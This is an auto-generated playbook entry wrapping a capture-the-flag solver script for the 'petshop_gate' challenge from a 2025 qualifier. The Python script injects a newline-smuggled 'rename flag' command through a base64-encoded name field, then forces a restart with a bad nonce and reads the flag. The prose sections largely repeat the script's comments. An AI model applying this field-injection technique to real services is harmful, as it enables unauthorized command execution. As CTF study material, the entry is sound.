# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16C21D95E99A6CC5`
> Repository: Nautilus-Institute/quals-2025
> Original path: petshop_gate/solver/solver.py
> Source: https://github.com/Nautilus-Institute/quals-2025/blob/94ef8d5614c0b7dd49135e2bbc15e0a947e6ee2d/petshop_gate/solver/solver.py
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Quals 2025
**Difficulty:** 

## Description

# This is a ticket server, so we need to send the ticket # put in a wrong nonce so it restarts

## Concept

# This is a ticket server, so we need to send the ticket # put in a wrong nonce so it restarts

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous

## Tools

netcat

## Phases

### analysis: Review the documented script

# This is a ticket server, so we need to send the ticket # put in a wrong nonce so it restarts

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import os
import re
import sys
import base64

import nclib

def main():
    HOST = os.environ.get("HOST", "localhost")
    PORT = int(os.environ.get("PORT", 1337))

    nc = nclib.Netcat(HOST, PORT)

    first_line = nc.recv(7)
    if first_line == b"Ticket ":
        # This is a ticket server, so we need to send the ticket
        ticket = os.environ["TICKET"]
        nc.sendline(ticket)

    nc.recvuntil(b"Please enter your name: ")
    nc.sendline(b"base64:" + base64.b64encode(b"\nrename flag pet_pow_4e09:abcd\n"))
    nc.recvuntil(b"your nonce:")

    # put in a wrong nonce so it restarts
    nc.sendline(b"aaaaaaaaaa")

    nc.recvuntil(b"Please enter your name: ")
    nc.sendline(b"abcd")
    nc.recvuntil(b"\n")
    data = nc.recvuntil(b"your nonce:").decode("utf-8")
    print(data)
    m = re.search(r"Prefix: ([^\n]*)", data)
    if m is None:
        print("Flag is not found in the output\n")
    else:
        print(m.group(1))

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Nautilus-Institute/quals-2025`
- Path: `petshop_gate/solver/solver.py`
- Commit: `94ef8d5614c0b7dd49135e2bbc15e0a947e6ee2d`
- URL: https://github.com/Nautilus-Institute/quals-2025/blob/94ef8d5614c0b7dd49135e2bbc15e0a947e6ee2d/petshop_gate/solver/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
